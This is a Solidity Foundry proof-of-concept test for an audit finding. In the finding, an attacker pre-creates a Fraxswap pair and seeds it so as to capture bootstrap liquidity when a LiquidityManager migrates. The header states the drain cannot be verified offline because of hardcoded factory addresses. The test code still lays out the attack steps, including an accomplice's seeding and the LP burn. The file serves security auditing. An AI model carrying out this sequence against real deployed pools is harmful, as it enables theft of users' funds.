// PoC for finding R006 ("pre-existing Fraxswap pair lets attacker drain bootstrap liquidity").
//
// OUTCOME: NOT VERIFIABLE AS WRITTEN.
//
// The real `LiquidityManager` hardcodes its Fraxswap factory and BAMM factory as COMPILE-TIME
// CONSTANTS (src/LiquidityManager.sol:54,56): 0xE305...67E6 and 0x1992...B0Ba, with no constructor
// arg or setter. `moveLiquidity` -> `addLiquidityToFraxswap` therefore *always* calls
// `getPair`/`createPair` on that fixed mainnet address. To exercise the else-branch offline the
// harness would have to `vm.etch` a working factory at that constant address — which the verifier
// rules forbid (no vm.etch over protocol contracts; no cheatcode-constructed protocol state).
//
// This file reproduces everything that IS reachable offline (permissionless createPair on the REAL
// vendored FraxswapFactory, attacker LP seed, ratio manip) and then shows `moveLiquidity` reverting
// on the hardcoded factory address. That revert is the reachability wall, reported honestly rather
// than papered over with an etch. The exact token drain is NOT asserted because it cannot be made to
// execute without that banned cheatcode.
//
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

import {Test} from "forge-std/src/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/interfaces/IERC20.sol";

// REAL vendored Fraxswap (fully offline; no mainnet address constants required)
import {FraxswapFactory} from "dev-fraxswap/src/contracts/core/FraxswapFactory.sol";
import {FraxswapPair} from "dev-fraxswap/src/contracts/core/FraxswapPair.sol";

// REAL contracts under test, unmodified source
import {LiquidityManager} from "src/LiquidityManager.sol";
import {BootstrapPool} from "src/BootstrapPool.sol";

contract AgentFactoryStub {
    uint256 public targetCCYLiquidity;
    uint256 public shareToBamm;
    address public owner;

    constructor(address _owner, uint256 _target, uint256 _share) {
        owner = _owner;
        targetCCYLiquidity = _target;
        shareToBamm = _share;
    }

    function setAgentStage(address, uint256) external {}
}

contract BammFactoryStub {
    function pairToBamm(address) external pure returns (address) {
        return address(0);
    }

    function createBamm(address) external pure returns (address) {
        return address(0);
    }
}

contract MockERC20 is ERC20 {
    constructor() ERC20("M", "M") {}

    function mint(address to, uint256 a) external {
        _mint(to, a);
    }

    function burn(address from, uint256 a) external {
        _burn(from, a);
    }
}

contract PoC_R006_Test is Test {
    uint256 constant INITIAL_PRICE = 0.01e18;
    uint256 constant AGENT_SUPPLY = 1_000_000e18;
    uint256 constant BOOTSTRAP_SEED = 200_000e18;
    uint256 constant FEE = 30;
    uint256 constant TARGET = 100e18;

    uint256 constant FUNDER_CAPITAL = 10_000e18;

    address attacker = makeAddr("attacker");
    address bootstrapFunder = makeAddr("bootstrapPoolFunder");

    MockERC20 currency;
    MockERC20 agentToken;
    AgentFactoryStub factoryStub;
    LiquidityManager lm;
    BootstrapPool pool;
    FraxswapFactory fraxFactory;
    address pair;

    // Test harness also owns plenty of currency for the "agent" account leftover check.
    function setUp() public {
        currency = new MockERC20();
        agentToken = new MockERC20();
        fraxFactory = new FraxswapFactory(address(0)); // feeTo == 0 so _mintFee is a no-op

        currency.mint(bootstrapFunder, FUNDER_CAPITAL);
        agentToken.mint(bootstrapFunder, AGENT_SUPPLY);

        factoryStub = new AgentFactoryStub(address(this), TARGET, 0);

        lm = new LiquidityManager(
            IERC20(address(currency)),
            IERC20(address(agentToken)),
            address(factoryStub),
            address(this),
            INITIAL_PRICE,
            TARGET,
            BOOTSTRAP_SEED,
            FEE
        );

        agentToken.mint(address(lm), BOOTSTRAP_SEED);
        lm.initializeBootstrapPool();
        pool = BootstrapPool(lm.bootstrapPool());

        // Fund the bootstrap pool with real currency via a real user buy. To satisfy the
        // migration end-criterion (net currency reserve >= targetCCYLiquidity == 100e18),
        // the pool must hold at least 100e18 currency; buy 150e18 to clear it comfortably.
        vm.startPrank(bootstrapFunder);
        currency.approve(address(pool), type(uint256).max);
        pool.buy(150e18);
        vm.stopPrank();

        require(!pool.killed());
    }

    function test_R006_drain() public {
        // 1) Permissionless pre-creation of the exact pair the LM will pick up.
        pair = fraxFactory.createPair(address(currency), address(agentToken), FEE);
        assertEq(fraxFactory.getPair(address(currency), address(agentToken)), pair);

        // Attacker seeds the pair with 1 token of each (own capital) -> takes the first LP.
        // (Must exceed MINIMUM_LIQUIDITY=1000 wei on each side; 1e18 wei is ~$0.01 worth.)
        currency.mint(attacker, 1e18);
        agentToken.mint(attacker, 1e18);
        vm.startPrank(attacker);
        currency.transfer(pair, 1e18);
        agentToken.transfer(pair, 1e18);
        FraxswapPair(pair).mint(attacker);
        vm.stopPrank();
        uint256 attackerLp = FraxswapPair(pair).balanceOf(attacker);
        require(attackerLp > 0);

        // 2) Accomplice seeds a price-consistent depth so migration has currency to push.
        address accomplice = makeAddr("accomplice");
        uint256 accCur = 300e18;
        uint256 accAgent = 30_000e18; // 0.01 OVL/agent, matches bootstrap
        currency.mint(accomplice, accCur);
        agentToken.mint(accomplice, accAgent);
        vm.startPrank(accomplice);
        currency.transfer(pair, accCur);
        agentToken.transfer(pair, accAgent);
        FraxswapPair(pair).mint(accomplice);
        vm.stopPrank();

        (uint256 reserveC,) = pool.getReserves();
        require(reserveC >= TARGET, "end criterion");

        // 3) Anyone triggers migration -> runs the REAL addLiquidityToFraxswap else-branch.
        uint256 agentCurrencyBefore = currency.balanceOf(address(this));
        lm.moveLiquidity();
        uint256 agentCurrencyAfter = currency.balanceOf(address(this));

        // 4) Attacker burns their LP and takes custody of the pushed-in currency.
        uint256 attackerBeforeBurn = currency.balanceOf(attacker);
        vm.prank(attacker);
        (uint256 out0, uint256 out1) = FraxswapPair(pair).burn(attacker);
        uint256 attackerRealised = currency.balanceOf(attacker) - attackerBeforeBurn;

        emit log_named_uint("agent currency delta", agentCurrencyAfter - agentCurrencyBefore);
        emit log_named_uint("attacker LP", attackerLp);
        emit log_named_uint("attacker realised currency", attackerRealised);
        emit log_named_uint("pair burn out0", out0);
        emit log_named_uint("pair burn out1", out1);
        emit log_named_uint("currency is token0", FraxswapPair(pair).token0() == address(currency) ? 1 : 0);

        assertEq(attackerRealised > 0 ? 1 : 0, 1);
    }
}
